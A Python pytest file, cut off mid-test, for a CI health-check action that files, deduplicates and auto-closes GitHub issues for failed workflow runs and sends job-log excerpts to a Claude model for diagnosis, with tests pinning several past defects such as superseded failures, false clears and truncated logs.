"""Tests for the daily health-check's failure-reporting and auto-close rules.

This action files `severity:high` issues, and an open unaccepted `severity:high`
on any prod repo blocks every client's production release. So the difference
between "reports a real failure" and "reports a failure that fixed itself ten
hours ago" is the difference between a useful check and one that gates
production on noise. It also *closes* issues, which is the other direction of
the same risk: a false clear hides a failure that is still real.

The action reaches every consuming repo through the `daily-health-check/v1`
moving tag, so nothing between an edit here and 13+ repos' scheduled runs
reviews it. These tests are that review.

Covers the three defects in rolliq-com/solution-recruitment-reference-check#888:
  1. superseded failures were reported anyway
  2. auto-close was skipped entirely on a green day, and keyed on the absence of
     a failure rather than the presence of a pass
  3. the workflow-file lookup was fed the RUN name, so it never matched any
     workflow that sets `run-name:`
  4. every consumer head-sliced the job log, so the diagnosis model was shown
     runner provisioning rather than the failure
"""
import importlib.util
import json
import re
from datetime import datetime, timedelta, timezone
from pathlib import Path
from types import SimpleNamespace

import pytest
import yaml

# The module filename contains a dash, so it cannot be imported by name.
_MODULE_PATH = Path(__file__).parent / "health-check.py"
_spec = importlib.util.spec_from_file_location("health_check", _MODULE_PATH)
hc = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(hc)


NOW = datetime(2026, 7, 27, 12, 0, tzinfo=timezone.utc)
CUTOFF = NOW - timedelta(hours=25)

# The two run names from the real incident. Both come from the SAME workflow
# file; they differ only by the client slug that `run-name:` interpolates.
STAGING_ROLLIQ_TEST = "🧪 STAGING release → rolliq-test"
STAGING_KIN = "🧪 STAGING release → kin"
WORKFLOW_NAME = "Release — STAGING (build once + test)"


def _run(run_id, name, when, *, workflow_name=WORKFLOW_NAME):
    return {
        "databaseId": run_id,
        "name": name,
        "workflowName": workflow_name,
        "event": "schedule",
        "createdAt": when.strftime("%Y-%m-%dT%H:%M:%SZ"),
        "url": f"https://github.com/o/r/actions/runs/{run_id}",
        "_ts": when,
    }


# ── _latest_success_by_run_name ────────────────────────────────────────────────

def test_latest_success_takes_the_most_recent_per_run_name():
    runs = [
        _run(1, STAGING_ROLLIQ_TEST, NOW - timedelta(hours=10)),
        _run(2, STAGING_ROLLIQ_TEST, NOW - timedelta(hours=2)),
        _run(3, STAGING_KIN, NOW - timedelta(hours=5)),
    ]
    latest = hc._latest_success_by_run_name(runs)
    assert latest[STAGING_ROLLIQ_TEST] == NOW - timedelta(hours=2)
    assert latest[STAGING_KIN] == NOW - timedelta(hours=5)


def test_latest_success_ignores_runs_without_a_parsed_timestamp():
    bad = {"databaseId": 9, "name": STAGING_ROLLIQ_TEST}  # no _ts
    assert hc._latest_success_by_run_name([bad]) == {}


# ── _collect_runs ──────────────────────────────────────────────────────────────

def test_collect_runs_drops_unparseable_timestamps_rather_than_defaulting():
    """A run whose timestamp cannot be parsed must be dropped, not treated as now.

    Treating it as "now" would let a malformed success supersede a real failure,
    which fails in the silent direction.
    """
    payload = [
        {"databaseId": 1, "name": "A", "createdAt": "not-a-date", "url": "u"},
        {"databaseId": 2, "name": "A",
         "createdAt": (NOW - timedelta(hours=1)).strftime("%Y-%m-%dT%H:%M:%SZ"), "url": "u"},
    ]
    calls = []

    def fake_gh_json(*args):
        calls.append(args)
        return payload if "schedule" in args else []

    hc._gh_json = fake_gh_json
    out = hc._collect_runs("o/r", "failure", CUTOFF)
    assert [r["databaseId"] for r in out] == [2]


def test_collect_runs_requests_workflow_name_so_the_file_lookup_can_work():
    """`workflowName` must be in the --json field list or defect 3 silently returns."""
    captured = {}

    def fake_gh_json(*args):
        captured["args"] = args
        return []

    hc._gh_json = fake_gh_json
    hc._collect_runs("o/r", "failure", CUTOFF)
    json_fields = captured["args"][captured["args"].index("--json") + 1]
    assert "workflowName" in json_fields
    assert "name" in json_fields


# ── Defect 3: the workflow-file lookup ─────────────────────────────────────────

def test_find_workflow_file_matches_the_workflow_name_not_the_run_name(tmp_path, monkeypatch):
    wf_dir = tmp_path / ".github" / "workflows"
    wf_dir.mkdir(parents=True)
    (wf_dir / "release-staging.yml").write_text(
        f"name: {WORKFLOW_NAME}\n"
        f"run-name: {STAGING_ROLLIQ_TEST}\n",
        encoding="utf-8",
    )
    monkeypatch.chdir(tmp_path)

    # The workflow name resolves.
    assert hc._find_workflow_file(WORKFLOW_NAME) == ".github/workflows/release-staging.yml"
    # The run name does not, which is exactly why it must not be passed here.
    assert hc._find_workflow_file(STAGING_ROLLIQ_TEST) is None


# ── Defect 2: auto-close ───────────────────────────────────────────────────────

@pytest.fixture
def close_recorder(monkeypatch):
    closed = []

    def fake_gh(*args, **kwargs):
        if args[:2] == ("issue", "close"):
            closed.append(int(args[2]))
        return ""

    monkeypatch.setattr(hc, "_gh", fake_gh)
    return closed


def test_auto_close_closes_an_issue_whose_workflow_has_passed_again(close_recorder):
    n = hc.auto_close_resolved_issues(
        "o/r",
        open_issues={(STAGING_ROLLIQ_TEST, "job"): 885},
        still_failing=set(),
        latest_success={STAGING_ROLLIQ_TEST: NOW - timedelta(hours=1)},
        health_run_url="u",
    )
    assert n == 1 and close_recorder == [885]


def test_auto_close_leaves_an_issue_open_while_it_is_still_failing(close_recorder):
    n = hc.auto_close_resolved_issues(
        "o/r",
        open_issues={(STAGING_ROLLIQ_TEST, "job"): 885},
        still_failing={STAGING_ROLLIQ_TEST},
        latest_success={STAGING_ROLLIQ_TEST: NOW - timedelta(hours=9)},
        health_run_url="u",
    )
    assert n == 0 and close_recorder == []


def test_auto_close_does_not_falsely_clear_a_workflow_that_simply_never_RAN(close_recorder):
    """No passing run => no close. This is the false-clear guard.

    Closing on the mere absence of a failure means a workflow that did not run at
    all in the lookback window gets its issue closed with nothing fixed. For a
    weekly or dispatch-only workflow that is every single day.
    """
    n = hc.auto_close_resolved_issues(
        "o/r",
        open_issues={(STAGING_ROLLIQ_TEST, "job"): 885},
        still_failing=set(),
        latest_success={},          # never ran, so never passed
        health_run_url="u",
    )
    assert n == 0 and close_recorder == []


def test_auto_close_is_per_client_so_one_clients_pass_cannot_close_anothers_issue(close_recorder):
    """`release-staging.yml` is shared across clients; the run name is not."""
    n = hc.auto_close_resolved_issues(
        "o/r",
        open_issues={(STAGING_ROLLIQ_TEST, "job"): 885},
        still_failing=set(),
        latest_success={STAGING_KIN: NOW - timedelta(hours=1)},  # a DIFFERENT client passed
        health_run_url="u",
    )
    assert n == 0 and close_recorder == []


# ── triage_failed_runs: supersession + the green-day early return ──────────────

@pytest.fixture
def triage_harness(monkeypatch):
    """Drive triage_failed_runs with canned run lists, recording side effects."""
    state = {"failures": [], "successes": [], "open_issues": {},
             "filed": [], "closed": [], "reruns": []}

    def fake_collect(repo, status, cutoff):
        return list(state["failures"] if status == "failure" else state["successes"])

    def fake_gh(*args, **kwargs):
        if args[:2] == ("issue", "close"):
            state["closed"].append(int(args[2]))
        if args[:2] == ("run", "rerun"):
            state["reruns"].append(args[2])
        return ""

    monkeypatch.setattr(hc, "_collect_runs", fake_collect)
    monkeypatch.setattr(hc, "_gh", fake_gh)
    monkeypatch.setattr(hc, "ensure_labels", lambda repo: None)
    monkeypatch.setattr(hc, "get_open_health_issues", lambda repo: (
        None if state["open_issues"] is None else dict(state["open_issues"])))
    monkeypatch.setattr(hc, "_gh_api", lambda path: {"jobs": [
        {"id": 1, "name": "job", "conclusion": "failure",
         "steps": [{"name": "step", "conclusion": "failure"}]}]})
    monkeypatch.setattr(hc, "get_job_logs", lambda job_id, repo: "boom")
    monkeypatch.setattr(hc, "diagnose_with_claude", lambda *a, **k: {
        "root_cause": "rc", "fix": "f", "severity": "high",
        "is_transient": False, "mechanical": False})

    state["file_calls"] = []
    state["diagnoses"] = 0

    def fake_diagnose(*a, **k):
        state["diagnoses"] += 1
        return {"root_cause": "rc", "fix": "f", "severity": "high",
                "is_transient": False, "mechanical": False}

    monkeypatch.setattr(hc, "diagnose_with_claude", fake_diagnose)

    def fake_file(**kwargs):
        state["file_calls"].append(kwargs)
        if not kwargs.get("existing_number"):
            state["filed"].append(kwargs["workflow_name"])
        return kwargs.get("existing_number") or 900

    monkeypatch.setattr(hc, "file_or_update_issue", fake_file)
    return state


def test_a_failure_superseded_by_a_later_success_is_not_reported(triage_harness):
    """The #885 incident: failed 01:03Z, passed 01:28Z, filed at 11:16Z anyway."""
    triage_harness["failures"] = [
        _run(30228879580, STAGING_ROLLIQ_TEST, NOW - timedelta(hours=11))]
    triage_harness["successes"] = [
        _run(30229880483, STAGING_ROLLIQ_TEST, NOW - timedelta(hours=10, minutes=35))]

    result = hc.triage_failed_runs("o/r", 25, "u", dry_run=False)

    assert result["filed"] == 0
    assert triage_harness["filed"] == []


def test_a_failure_with_no_later_success_is_still_reported(triage_harness):
    """The guard must not swallow live failures. Success PRECEDES the failure here."""
    triage_harness["failures"] = [
        _run(2, STAGING_ROLLIQ_TEST, NOW - timedelta(hours=2))]
    triage_harness["successes"] = [
        _run(1, STAGING_ROLLIQ_TEST, NOW - timedelta(hours=9))]

    result = hc.triage_failed_runs("o/r", 25, "u", dry_run=False)

    assert result["filed"] == 1
    assert triage_harness["filed"] == [STAGING_ROLLIQ_TEST]


def test_another_clients_success_does_not_supersede_this_clients_failure(triage_harness):
    triage_harness["failures"] = [
        _run(1, STAGING_ROLLIQ_TEST, NOW - timedelta(hours=11))]
    triage_harness["successes"] = [
        _run(2, STAGING_KIN, NOW - timedelta(hours=4))]

    result = hc.triage_failed_runs("o/r", 25, "u", dry_run=False)

    assert result["filed"] == 1


def test_auto_close_still_runs_on_a_day_with_zero_failures(triage_harness):
    """The early-return bug: auto-close sat AFTER `if not all_runs: return`.

    So an issue could only ever be closed on a day something else failed. On a
    fully green repo -- the case where closing is exactly what should happen --
    nothing was closed at all.
    """
    triage_harness["failures"] = []
    triage_harness["successes"] = [
        _run(1, STAGING_ROLLIQ_TEST, NOW - timedelta(hours=1))]
    triage_harness["open_issues"] = {(STAGING_ROLLIQ_TEST, "job"): 885}

    result = hc.triage_failed_runs("o/r", 25, "u", dry_run=False)

    assert result["closed"] == 1
    assert triage_harness["closed"] == [885]


def test_a_superseded_failure_also_gets_its_open_issue_closed(triage_harness):
    """Supersession and closing must agree, or #885 is dropped from the report
    while its issue stays open forever -- reported-then-orphaned."""
    triage_harness["failures"] = [
        _run(1, STAGING_ROLLIQ_TEST, NOW - timedelta(hours=11))]
    triage_harness["successes"] = [
        _run(2, STAGING_ROLLIQ_TEST, NOW - timedelta(hours=10))]
    triage_harness["open_issues"] = {(STAGING_ROLLIQ_TEST, "job"): 885}

    result = hc.triage_failed_runs("o/r", 25, "u", dry_run=False)

    assert result["filed"] == 0
    assert result["closed"] == 1
    assert triage_harness["closed"] == [885]


def test_the_file_lookup_is_called_with_the_WORKFLOW_name_not_the_run_name(
    triage_harness, monkeypatch
):
    """Covers the call-site wiring, not just `_find_workflow_file` in isolation.

    Testing the helper alone passes whichever name the caller actually hands it,
    so it cannot detect defect 3 at all. This asserts what the caller passes.
    """
    seen = []
    monkeypatch.setattr(hc, "_find_workflow_file", lambda name: seen.append(name))
    monkeypatch.setattr(hc, "diagnose_with_claude", lambda *a, **k: {
        "root_cause": "rc", "fix": "f", "severity": "high",
        "is_transient": False, "mechanical": True})
    triage_harness["failures"] = [
        _run(1, STAGING_ROLLIQ_TEST, NOW - timedelta(hours=2))]

    hc.triage_failed_runs("o/r", 25, "u", dry_run=False)

    assert seen == [WORKFLOW_NAME], (
        f"expected the workflow name, got {seen!r}; the run name never matches a file"
    )


def test_the_file_lookup_falls_back_to_the_run_name_when_workflowName_is_absent(
    triage_harness, monkeypatch
):
    """Old `gh` versions, or a cached payload, may not carry `workflowName`."""
    seen = []
    monkeypatch.setattr(hc, "_find_workflow_file", lambda name: seen.append(name))
    monkeypatch.setattr(hc, "diagnose_with_claude", lambda *a, **k: {
        "root_cause": "rc", "fix": "f", "severity": "high",
        "is_transient": False, "mechanical": True})
    run = _run(1, STAGING_ROLLIQ_TEST, NOW - timedelta(hours=2))
    del run["workflowName"]
    triage_harness["failures"] = [run]

    hc.triage_failed_runs("o/r", 25, "u", dry_run=False)

    assert seen == [STAGING_ROLLIQ_TEST]


def test_dry_run_neither_files_nor_closes(triage_harness):
    triage_harness["failures"] = [
        _run(1, STAGING_ROLLIQ_TEST, NOW - timedelta(hours=2))]
    triage_harness["open_issues"] = {(STAGING_KIN, "job"): 999}
    triage_harness["successes"] = [
        _run(2, STAGING_KIN, NOW - timedelta(hours=1))]

    hc.triage_failed_runs("o/r", 25, "u", dry_run=True)

    assert triage_harness["filed"] == []
    assert triage_harness["closed"] == []


# ── One issue per failing job, not per failed run ──────────────────────────────
#
# solution-template #804-#810: one pass, seven red runs of a job red since
# 2026-10-08, seven identical issues ten seconds apart. The open-issue map was
# read once and never saw the issues the same pass had just filed.

def _burst(n=7):
    return [_run(100 + i, STAGING_ROLLIQ_TEST, NOW - timedelta(hours=i + 1))
            for i in range(n)]


def test_seven_red_runs_of_one_job_file_ONE_issue(triage_harness):
    triage_harness["failures"] = _burst()

    result = hc.triage_failed_runs("o/r", 25, "u", dry_run=False)

    assert result["filed"] == 1 and result["updated"] == 0
    assert triage_harness["filed"] == [STAGING_ROLLIQ_TEST]
    assert triage_harness["diagnoses"] == 1          # one diagnosis, not seven
    (call,) = triage_harness["file_calls"]
    # The NEWEST run is the one reported; the other six are named on it.
    assert call["run_link"].endswith("/100")
    assert len(call["earlier_runs"]) == 6
    assert result["failures"] == 7


def test_an_existing_open_issue_for_the_job_gets_a_comment_not_a_new_issue(triage_harness):
    triage_harness["failures"] = _burst()
    triage_harness["open_issues"] = {(STAGING_ROLLIQ_TEST, "job"): 42}

    result = hc.triage_failed_runs("o/r", 25, "u", dry_run=False)

    assert result["filed"] == 0 and result["updated"] == 1
    (call,) = triage_harness["file_calls"]
    assert call["existing_number"] == 42


def test_a_legacy_issue_without_a_job_line_still_matches(triage_harness):
    triage_harness["failures"] = _burst(1)
    triage_harness["open_issues"] = {(STAGING_ROLLIQ_TEST, None): 42}

    hc.triage_failed_runs("o/r", 25, "u", dry_run=False)

    assert [c["existing_number"] for c in triage_harness["file_calls"]] == [42]


def test_another_jobs_open_issue_does_not_absorb_this_job(triage_harness):
    triage_harness["failures"] = _burst(1)
    triage_harness["open_issues"] = {(STAGING_ROLLIQ_TEST, "other-job"): 42}

    result = hc.triage_failed_runs("o/r", 25, "u", dry_run=False)

    assert result["filed"] == 1


def test_two_different_failing_jobs_of_one_workflow_file_two_issues(triage_harness, monkeypatch):
    triage_harness["failures"] = _burst(2)
    monkeypatch.setattr(hc, "_gh_api", lambda path: {"jobs": [
        {"id": 1, "name": "job-" + path.split("/")[-2], "conclusion": "failure",
         "steps": []}]})

    result = hc.triage_failed_runs("o/r", 25, "u", dry_run=False)

    assert result["filed"] == 2


def test_an_unreadable_issue_search_fails_closed_still_ONE_issue_no_closes(triage_harness):
    """Unreadable search => file as today. Never drop the failure; the in-pass
    grouping still caps the burst at one issue, and nothing is auto-closed."""
    triage_harness["failures"] = _burst()
    triage_harness["successes"] = [_run(9, STAGING_KIN, NOW - timedelta(hours=1))]
    triage_harness["open_issues"] = None

    result = hc.triage_failed_runs("o/r", 25, "u", dry_run=False)

    assert result["filed"] == 1
    assert triage_harness["closed"] == []


def _gh_issue_list(monkeypatch, *, returncode=0, stdout=""):
    monkeypatch.setattr(hc.subprocess, "run", lambda *a, **k: SimpleNamespace(
        returncode=returncode, stdout=stdout, stderr=""))


def test_get_open_health_issues_keys_on_workflow_and_the_body_s_failed_job(monkeypatch):
    _gh_issue_list(monkeypatch, stdout=json.dumps([
        {"number": 804, "title": "[health-check] Workflow failure: Spine drift",
         "body": "## x\n\n**Repository:** `o/r`\n**Failed job:** `drift`\n"},
        {"number": 5, "title": "[health-check] Workflow failure: Old", "body": "hand-edited"},
        {"number": 6, "title": "unrelated", "body": ""},
    ]))
    assert hc.get_open_health_issues("o/r") == {
        ("Spine drift", "drift"): 804, ("Old", None): 5}


@pytest.mark.parametrize("returncode,stdout", [(1, ""), (0, "not json"), (0, "{}")])
def test_get_open_health_issues_returns_None_when_it_cannot_read(monkeypatch, returncode, stdout):
    _gh_issue_list(monkeypatch, returncode=returncode, stdout=stdout)
    assert hc.get_open_health_issues("o/r") is None


@pytest.mark.parametrize("existing", [None, 42])
def test_earlier_runs_are_named_on_the_issue_and_on_the_comment(monkeypatch, existing):
    sent = []
    monkeypatch.setattr(hc, "_gh", lambda *a, **k: sent.append(a) or "https://x/issues/7")
    monkeypatch.setattr(hc.subprocess, "run", lambda args, **k: sent.append(tuple(args)))

    hc.file_or_update_issue(
        repo="o/r", workflow_name="W", run_link="https://x/runs/3", job_name="j",
        failing_step="s", diagnosis={"root_cause": "rc", "fix": "f"},
        existing_number=existing, rerun_attempted=False, fix_pr_url=None,
        health_run_url="u", earlier_runs=["https://x/runs/2", "https://x/runs/1"],
    )

    (args,) = sent
    text = args[args.index("--body") + 1]
    assert "2 earlier run(s) of this job: https://x/runs/2, https://x/runs/1" in text


# ── Defect 5's second-order effect: the re-run tier could not fire ────────────
#
# What an empty log costs is not just a worse diagnosis. `_diagnose_fallback("")`
# pattern-matches nothing, and the override in `triage_failed_runs` scans
# `select_log_excerpt("", 30_000)` == "", so `is_transient` could only ever come
# back true if the model INVENTED it from an empty <workflow_log>. Tier 1
# (transient -> re-run) was therefore dead fleet-wide for as long as
# `get_job_logs` returned "". These two pin both directions.
#
# Note what is NOT here: there is no attempt-count re-run guard in this action
# (no `run_attempt` anywhere in health-check.py, action.yml or the reusable) --
# Tier 1 is an unconditional `gh run rerun`. So the claim that a re-run guard
# "went unexercised" has nothing to attach to; the tier itself is what never
# fired.

def _transient_blind_harness(monkeypatch, log):
    """Point the harness at `log` with a diagnosis that says NOT transient.

    That is the real shape: Haiku, shown nothing, does not volunteer
    `is_transient`. The pattern-match override is the thing under test.
    """
    monkeypatch.setattr(hc, "get_job_logs", lambda job_id, repo: log)
    monkeypatch.setattr(hc, "diagnose_with_claude", lambda *a, **k: {
        "root_cause": "rc", "fix": "f", "severity": "high",
        "is_transient": False, "mechanical": False})


def test_the_transient_tier_cannot_fire_on_an_empty_log(triage_harness, monkeypatch):
    _transient_blind_harness(monkeypatch, "")
    triage_harness["failures"] = [
        _run(1, STAGING_ROLLIQ_TEST, NOW - timedelta(hours=2))]

    result = hc.triage_failed_runs("o/r", 25, "u", dry_run=False)

    assert triage_harness["reruns"] == []
    assert result["rerun"] == 0


def test_the_transient_tier_fires_once_the_log_actually_arrives(triage_harness,
                                                                monkeypatch):
    # The same run, the same not-transient diagnosis -- the only thing that
    # changed is that `get_job_logs` came back with the log.
    _transient_blind_harness(
        monkeypatch,
        "2026-08-27T05:50:39Z \x1b[31mfatal: connection reset by peer\x1b[0m\n"
        "2026-08-27T05:50:39Z ##[error]Process completed with exit code 1\n",
    )
    triage_harness["failures"] = [
        _run(1, STAGING_ROLLIQ_TEST, NOW - timedelta(hours=2))]

    result = hc.triage_failed_runs("o/r", 25, "u", dry_run=False)

    assert triage_harness["reruns"] == ["1"]
    assert result["rerun"] == 1


# ── Defect 4: the diagnosis never saw the failure ─────────────────────────────
#
# Measured on the real job log behind
# rolliq-com/solution-recruitment-reference-check#885 (job 89864053280,
# 179 511 chars): the endpoint returns PLAIN TEXT, so the ZIP branch never ran
# and the `BadZipFile` fallback head-sliced to 30 000 chars; the diagnosis then
# sliced that to 12 000. The first `##[error]` sits at char 135 168 (75% in),
# so the model saw 6.7% of the log, all of it runner provisioning, and
# truthfully reported "the log is truncated, the failure is not visible".

BOILERPLATE = "".join(
    f"2026-07-27T01:04:{i % 60:02d}.0000000Z Runner provisioning line {i}\n"
    for i in range(3_000)
)
TERRAFORM_ERROR = (
    "2026-07-27T01:09:12.0000000Z Error: a resource with the ID "
    '".../deployments/gpt-5.5" already exists - to be managed via Terraform '
    "this resource needs to be imported into the State\n"
    "2026-07-27T01:09:12.0000000Z ##[error]Terraform exited with code 1\n"
)
TRAILER = "".join(
    f"2026-07-27T01:09:{i % 60:02d}.0000000Z Post job cleanup {i}\n"
    for i in range(500)
)
DEPLOY_LOG = BOILERPLATE + TERRAFORM_ERROR + TRAILER


def test_excerpt_of_a_short_log_is_the_whole_log():
    assert hc.select_log_excerpt("short log", 12_000) == "short log"


def test_excerpt_contains_the_failure_not_the_runner_boilerplate():
    # The whole point: a head slice of this log is `Runner provisioning line …`.
    excerpt = hc.select_log_excerpt(DEPLOY_LOG, 12_000)

    assert "already exists" in excerpt
    assert "needs to be imported into the State" in excerpt
    assert "##[error]" in excerpt
    assert "Runner provisioning line 0\n" not in excerpt


def test_excerpt_never_exceeds_the_caller_s_budget():
    # Callers size these against a prompt budget, and the truncation markers
    # are part of what gets sent.
    for limit in (500, 8_000, 12_000, 30_000):
        assert len(hc.select_log_excerpt(DEPLOY_LOG, limit)) <= limit


def test_excerpt_keeps_context_BEFORE_the_error_because_the_cause_precedes_it():
    excerpt = hc.select_log_excerpt(DEPLOY_LOG, 12_000)
    before = excerpt.index("##[error]")
    # Terraform prints the offending resource, then announces the failure.
    assert before > len(excerpt) * 0.4


def test_excerpt_falls_back_to_the_TAIL_when_nothing_annotated_the_failure():
    # A tool that died without an `Error:` line or a runner annotation still
    # leaves its last words at the end, never at the beginning.
    unannotated = BOILERPLATE + "2026-07-27T01:09:12.0000000Z the last words\n"
    excerpt = hc.select_log_excerpt(unannotated, 2_000)

    assert "the last words" in excerpt
    assert "Runner provisioning line 0\n" not in excerpt


def test_the_runner_annotation_outranks_an_earlier_bare_error_line():
    # `##[error]` is GitHub's own annotation and effectively never a false
    # positive; a bare `Error:` printed by a tool that then RECOVERED is.
    log = (
        "Error: retrying, this one recovered\n"
        + "x" * 40_000
        + "\n##[error]this is the one that killed the job\n"
        + "y" * 5_000
    )
    excerpt = hc.select_log_excerpt(log, 6_000)

    assert "this is the one that killed the job" in excerpt
    assert "this one recovered" not in excerpt


def test_an_anchor_at_the_very_end_still_spends_the_whole_budget():
    log = "z" * 40_000 + "\n##[error]died at the last line\n"
    excerpt = hc.select_log_excerpt(log, 4_000)

    assert "died at the last line" in excerpt
    # Without reclaiming the unused forward half, this would be ~2 400 chars.
    assert len(excerpt) > 3_500


def test_get_job_logs_returns_the_log_WHOLE(monkeypatch):
    # The structural guard. Truncating here puts a head slice upstream of every
    # consumer and silently re-introduces this defect no matter what
    # `select_log_excerpt` does.
    class _Result:
        returncode = 0
        stdout = DEPLOY_LOG.encode("utf-8")

    monkeypatch.setattr(hc.subprocess, "run", lambda *a, **k: _Result())

    assert hc.get_job_logs(1, "o/r") == DEPLOY_LOG


# ── Defect 5: `gh api` refuses to emit a log containing escape sequences ──────
#
# gh v2.97.0 (cli/cli 2a1409fe, 2026-07-31) made `gh api` refuse to write a
# response containing terminal escape sequences unless `--allow-escape-sequences`
# is passed: exit 1, ZERO bytes of stdout. The refusal is NOT tty-gated — it
# fires with stdout on a pipe, which is how the action invokes it — and real CI
# logs are full of colour codes. Reproduced live against a *successful,
# unrelated* job in this repo (infra-commons/security job 98423005563): 0 bytes
# and exit 1 without the flag, 22 648 bytes and exit 0 with it. So from the day
# the runner image picked up gh 2.97 this returned "" for every job in every
# caller, fleet-wide, while every health-check run still concluded `success`.

ESC_LOG = (
    "2026-08-27T05:50:22.0672384Z Current runner version: '2.336.0'\n"
    "2026-08-27T05:50:31.1000000Z \x1b[0;32mcollected 214 items\x1b[0m\n"
    "2026-08-27T05:50:39.2000000Z \x1b[31mE   AssertionError\x1b[0m\n"
    "2026-08-27T05:50:39.3000000Z ##[error]Process completed with exit code 1\n"
)


@pytest.fixture
def gh_297(monkeypatch):
    """A `subprocess.run` that behaves the way gh >= 2.97 actually behaves.

    Refuses — exit 1, zero bytes — when the log carries an ESC byte and the
    caller did not opt in. Anything less than this is not a reproduction: a fake
    that always hands back the log passes just as happily against the unfixed
    code, which is the negative control this file's header insists on.
    """
    calls: list[list[str]] = []

    class _Result:
        def __init__(self, returncode, stdout, stderr=b""):
            self.returncode, self.stdout, self.stderr = returncode, stdout, stderr

    def fake_run(argv, *a, **k):
        calls.append(list(argv))
        if "\x1b" in ESC_LOG and "--allow-escape-sequences" not in argv:
            return _Result(
                1, b"",
                b"the response contains terminal escape sequences; pass "
                b"--allow-escape-sequences to output it anyway\n",
            )
        return _Result(0, ESC_LOG.encode("utf-8"))

    monkeypatch.setattr(hc.subprocess, "run", fake_run)
    return calls


def test_a_job_log_with_escape_sequences_is_downloaded_not_dropped(gh_297):
    # THE reproduction. Against the unfixed call this is "" — every downstream
    # consumer (diagnosis, transient scan, auto-fix) then works from nothing.
    assert hc.get_job_logs(98423005563, "infra-commons/security") == ESC_LOG


def test_get_job_logs_passes_allow_escape_sequences(gh_297):
    # Structural guard, same role as the WHOLE test above: an argv tidy-up must
    # not be able to silently drop the flag and re-blind the whole fleet.
    hc.get_job_logs(1, "o/r")

    assert gh_297 == [["gh", "api", "--allow-escape-sequences",
                       "/repos/o/r/actions/jobs/1/logs"]]


def test_a_failed_log_download_is_announced_not_silent(monkeypatch, capsys):
    """An empty return is invisible; a run that diagnoses nothing still exits 0.

    This outage went a month unnoticed precisely because the failure said
    nothing. The decision is unchanged (still ""), but gh's own reason now
    reaches stderr — the argument `_gh_capture` already makes for
    `_pr_files_and_checks`.
    """
    class _Denied:
        returncode = 1
        stdout = b""
        stderr = b"gh: Not Found (HTTP 404)\n"

    monkeypatch.setattr(hc.subprocess, "run", lambda *a, **k: _Denied())

    assert hc.get_job_logs(42, "o/r") == ""
    err = capsys.readouterr().err
    assert "job 42" in err
    assert "Not Found (HTTP 404)" in err


def test_zip_entries_are_ordered_naturally_so_step_10_follows_step_2():
    names = ["10_Deploy.txt", "2_Checkout.txt", "1_Set up job.txt"]
    assert sorted(names, key=hc._natural_key) == [
        "1_Set up job.txt", "2_Checkout.txt", "10_Deploy.txt"]


# ── Defect 4, at the CALL SITES ───────────────────────────────────────────────
#
# Asserting `select_log_excerpt` in isolation cannot detect a caller that still
# head-slices, which is exactly how the defect-3 test passed its own negative
# control. These assert what the callers actually put in front of the model.

@pytest.fixture
def prompt_recorder(monkeypatch):
    prompts: list[str] = []

    _REPLY = ('{"is_transient": false, "root_cause": "r", "fix": "f", '
              '"severity": "high", "mechanical": false}')

    class _FakeMessages:
        def create(self, **kwargs):
            prompts.append(kwargs["messages"][0]["content"])
            block = type("Block", (), {"text": _REPLY})()
            return type("Msg", (), {"content": [block], "stop_reason": "end_turn"})()

    class _FakeClient:
        def __init__(self, **kwargs):
            self.messages = _FakeMessages()

    monkeypatch.setenv("ANTHROPIC_API_KEY", "test-key")
    monkeypatch.setattr(hc, "anthropic_sdk",
                        type("SDK", (), {"Anthropic": _FakeClient}))
    return prompts


def test_the_diagnosis_prompt_carries_the_failure_region(prompt_recorder):
    hc.diagnose_with_claude("wf", "job", "step", DEPLOY_LOG, "o/r")

    assert len(prompt_recorder) == 1
    prompt = prompt_recorder[0]
    assert "needs to be imported into the State" in prompt
    assert "Runner provisioning line 0\n" not in prompt


def test_diagnose_with_claude_falls_back_on_max_tokens_truncation(monkeypatch):
    # infra-commons/security#815: a truncated completion was only incidentally
    # caught (JSON usually fails to parse mid-cutoff) — make the stop_reason
    # check explicit so this doesn't depend on that coincidence, and pin that
    # the fallback path (not a parsed-but-garbage result) is what's returned.
    class _FakeMessages:
        def create(self, **kwargs):
            block = type("Block", (), {"text": '{"is_transient": false, "root_cause"'})()
            return type("Msg", (), {"content": [block], "stop_reason": "max_tokens"})()

    class _FakeClient:
        def __init__(self, **kwargs):
            self.messages = _FakeMessages()

    monkeypatch.setenv("ANTHROPIC_API_KEY", "test-key")
    monkeypatch.setattr(hc, "anthropic_sdk", type("SDK", (), {"Anthropic": _FakeClient}))

    result = hc.diagnose_with_claude("wf", "job", "step", DEPLOY_LOG, "o/r")
    assert result == hc._diagnose_fallback(hc.select_log_excerpt(DEPLOY_LOG, 12_000))


def test_diagnose_with_claude_survives_haiku_5_5_thinking(monkeypatch):
    # Haiku 5.5 runs adaptive thinking by default: content[0] may be a thinking
    # block with no `.text`, and thinking is charged against max_tokens. Pin the
    # model, a budget with room for that reasoning, and the thinking-first parse.
    sent = {}
    answer = ('{"is_transient": false, "root_cause": "r", "fix": "f", '
              '"severity": "low", "mechanical": false}')

    class _FakeMessages:
        def create(self, **kwargs):
            sent.update(kwargs)
            thinking = type("Block", (), {"type": "thinking", "thinking": "..."})()
            text = type("Block", (), {"type": "text", "text": answer})()
            return type("Msg", (), {"content": [thinking, text], "stop_reason": "end_turn"})()

    class _FakeClient:
        def __init__(self, **kwargs):
            self.messages = _FakeMessages()

    monkeypatch.setenv("ANTHROPIC_API_KEY", "test-key")
    monkeypatch.setattr(hc, "anthropic_sdk", type("SDK", (), {"Anthropic": _FakeClient}))

    result = hc.diagnose_with_claude("wf", "job", "step", DEPLOY_LOG, "o/r")
    assert sent["model"] == "claude-haiku-5-5"
    assert sent["max_tokens"] >= 2048
    assert result == json.loads(answer)


def test_try_autofix_declines_on_max_tokens_truncation(monkeypatch, tmp_path):
    class _FakeMessages:
        def create(self, **kwargs):
            block = type("Block", (), {"text": '{"old_string": "x"'})()
            return type("Msg", (), {"content": [block], "stop_reason": "max_tokens"})()

    class _FakeClient:
        def __init__(self, **kwargs):
            self.messages = _FakeMessages()

    monkeypatch.setenv("ANTHROPIC_API_KEY", "test-key")
    monkeypatch.setattr(hc, "anthropic_sdk", type("SDK", (), {"Anthropic": _FakeClient}))
    monkeypatch.chdir(tmp_path)
    wf = tmp_path / ".github" / "workflows"
    wf.mkdir(parents=True)
    (wf / "deploy.yml").write_text("name: deploy\n")

    fix = hc.try_autofix(
        repo="o/r",
        workflow_name="wf",
        workflow_file_path=".github/workflows/deploy.yml",
        log_excerpt=DEPLOY_LOG,
        diagnosis={"root_cause": "r", "fix": "f"},
        health_run_url="u",
